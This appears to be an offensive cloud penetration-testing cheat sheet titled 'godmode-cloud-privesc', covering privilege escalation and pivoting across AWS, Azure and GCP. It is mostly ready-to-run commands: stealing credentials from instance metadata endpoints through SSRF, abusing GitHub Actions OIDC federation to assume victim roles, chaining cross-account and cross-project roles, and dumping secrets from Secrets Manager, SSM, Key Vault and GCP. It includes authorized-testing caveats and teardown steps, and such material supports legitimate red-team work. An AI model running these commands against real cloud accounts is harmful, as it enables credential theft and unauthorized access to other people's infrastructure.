# Cross-Provider Cloud Privesc & Pivot Arsenal — `godmode-cloud-privesc`

The provider-agnostic command set: credential harvest, trust/federation abuse, and multi-cloud pivoting. For provider-specific syntax use `godmode-aws`, `godmode-azure-entra`, `godmode-gcp` (and their `arsenal.md`); this file is the *connective tissue* — the moves that span clouds. Authorized testing only; stop at scope boundaries.

Legend: 🔴 = writes/modifies / may cross a trust boundary (gate, authorize, revert).

---

## 1. "Who am I" in every cloud (run after every hop)

```bash
aws sts get-caller-identity                                   # AWS
az account show ; az ad signed-in-user show                   # Azure/Entra
gcloud auth list ; gcloud config list                         # GCP
# From a token only (no CLI): decode the JWT (Azure/GCP id-tokens) or call the identity endpoint
curl -s -H "Authorization: Bearer $T" https://graph.microsoft.com/v1.0/me
curl -s -H "Authorization: Bearer $T" https://www.googleapis.com/oauth2/v3/userinfo
```

---

## 2. The universal chain: SSRF → metadata → compute credentials

```bash
# AWS — IMDSv1 bare GET; IMDSv2 = PUT token + header (see godmode-aws)
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/<ROLE>
TOKEN=$(curl -sX PUT http://169.254.169.254/latest/api/token -H "X-aws-ec2-metadata-token-ttl-seconds: 21600")
curl -s -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/iam/security-credentials/<ROLE>
# AWS ECS/EKS alternatives:
curl http://169.254.170.2$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI                       # ECS task role
aws sts assume-role-with-web-identity --role-arn $AWS_ROLE_ARN --role-session-name x \
  --web-identity-token "$(cat $AWS_WEB_IDENTITY_TOKEN_FILE)"                             # EKS IRSA

# Azure — managed identity (header "Metadata: true")
curl -s -H "Metadata: true" \
 "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"
# App Service/Functions use $IDENTITY_ENDPOINT + $IDENTITY_HEADER, not 169.254.169.254:
curl -s -H "X-IDENTITY-HEADER: $IDENTITY_HEADER" "$IDENTITY_ENDPOINT?resource=https://management.azure.com/&api-version=2019-08-01"

# GCP — SA token (header "Metadata-Flavor: Google")
curl -s -H "Metadata-Flavor: Google" \
 "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"
```

Header realities (why some SSRF wins): AWS IMDSv2 / Azure / GCP all need a custom header → bare GET-only SSRF fails but header-forwarding/full-request SSRF works; AWS IMDSv1 needs none. After any token: **re-run "who am I"** and switch to the provider skill.

---

## 3. OIDC / federation trust abuse (keyless CI → cloud)

### GitHub Actions → AWS
```bash
# Inside a workflow you control (or any repo, if the role's trust omits/loosens `sub`):
TOKEN=$(curl -s -H "Authorization: bearer $ACTIONS_ID_TOKEN_REQUEST_TOKEN" \
  "$ACTIONS_ID_TOKEN_REQUEST_URL&audience=sts.amazonaws.com" | jq -r .value)
aws sts assume-role-with-web-identity --role-arn <victim_role_arn> \
  --role-session-name x --web-identity-token "$TOKEN"                                   # 🔴
# Decode the OIDC JWT to read the claims the trust policy checks (sub/aud/repo/ref):
echo "$TOKEN" | cut -d. -f2 | base64 -d 2>/dev/null | jq .
```

### GitHub Actions → Azure (federated credential on an app registration)
```bash
TOKEN=$(curl -s -H "Authorization: bearer $ACTIONS_ID_TOKEN_REQUEST_TOKEN" \
  "$ACTIONS_ID_TOKEN_REQUEST_URL&audience=api://AzureADTokenExchange" | jq -r .value)
az login --service-principal -u <appId> --tenant <tid> --federated-token "$TOKEN"       # 🔴
```

### GitHub Actions → GCP (Workload Identity Federation)
```bash
# Loose attribute mapping on the WIF provider = the GCP missing-`sub` analogue
TOKEN=$(curl -s -H "Authorization: bearer $ACTIONS_ID_TOKEN_REQUEST_TOKEN" \
  "$ACTIONS_ID_TOKEN_REQUEST_URL&audience=//iam.googleapis.com/projects/<n>/locations/global/workloadIdentityPools/<pool>/providers/<prov>" | jq -r .value)
# exchange via sts.googleapis.com:token then impersonate the mapped SA (google-github-actions/auth does this)
```

Watch for: missing `sub`, wildcard `sub` (`repo:org/*`), wrong `aud`, environment vs branch confusion. AWS guardrails (2023/2025) block only *new* bad trust policies — existing mis-scoped roles and any attacker-created successor role persist (Wiz; Datadog).

---

## 4. Trust-graph pivots

```bash
# AWS cross-account / cross-role — read every trust policy, chain AssumeRole
aws iam list-roles --query 'Roles[].{n:RoleName,t:AssumeRolePolicyDocument}'
aws sts assume-role --role-arn arn:aws:iam::<ext_acct>:role/<r> --role-session-name x --external-id <id>  # 🔴
# A low-priv role that can create a role (CloudFormation CAPABILITY_NAMED_IAM) mints a successor it controls 🔴
# GCP cross-project / cross-SA
gcloud auth print-access-token --impersonate-service-account=<sa_in_other_project>       # 🔴
# Azure cross-tenant / hybrid — multi-tenant consent, B2B guest, Entra Connect/PTA/Seamless SSO
az ad app permission list-grants ; roadrecon gather
# Confused-deputy: enumerate third-party cross-account roles granted to SaaS without ExternalId
aws iam list-roles --query "Roles[?contains(AssumeRolePolicyDocument, 'arn:aws:iam::') ].RoleName"
```

---

## 5. Secret harvest (fuel for the next hop / cross-cloud)

```bash
trufflehog filesystem ./repo --only-verified            # repo/CI secrets (keys for ANOTHER cloud)
trufflehog git https://github.com/<org>/<repo>
aws secretsmanager list-secrets ; aws ssm get-parameters-by-path --path / --recursive --with-decryption
az keyvault secret list --vault-name <v> ; az keyvault secret show --vault-name <v> -n <s>
gcloud secrets list ; gcloud secrets versions access latest --secret=<s>
# GitHub Actions variables/secrets, Terraform state, CI env, container image layers:
gh secret list ; gh variable list
# Look specifically for cross-cloud keys: a GCP key in AWS Secrets Manager, an Azure SP cred in a GH secret.
```

### CI supply-chain → secrets (CVE-2025-30066 class)
```text
# tj-actions/changed-files (Mar 2025): poisoned Action printed CI secrets (AWS keys, PATs, npm, RSA) to build logs
#   across 23k+ repos; chained from a reviewdog action compromise. Public-repo logs exposed secrets to everyone.
# Offensive relevance: a compromised/typosquatted Action in a victim's pipeline dumps the same cloud creds you'd
#   otherwise chase via OIDC. Defensive: pin Actions to commit SHAs, rotate exposed keys, scrub logs.
```

---

## 6. Blast-radius mapping (after every escalation)

Use each provider's own tooling (deep syntax lives in those skills — don't duplicate it here):
```bash
# AWS  (see godmode-aws)   — cloudfox aws --profile cur all-checks ; pmapper query 'preset privesc *' ; pacu iam__enum_permissions
# GCP  (see godmode-gcp)   — gcloud projects test-iam-permissions <p> --permissions=...  (what you HOLD) ; gcloud projects get-ancestors <p>
# Azure(see godmode-azure-entra) — roadrecon gather && roadrecon gui ; az role assignment list --all --include-inherited
# Multi-cloud CNAPP view (if you have read access to the client's tooling): Wiz/Orca/Prisma attack-path graph
```

Answer at each hop: *what can this identity touch, and does it cross my scope?* Stop and document the moment a pivot would leave an authorized account/tenant/project.

---

## 7. Teardown 🔴
Record and remove every created role/key/binding/consent/federated-credential/successor-role. A trust-policy fix does **not** remove an attacker-created principal — list those as residual backdoors in the report.
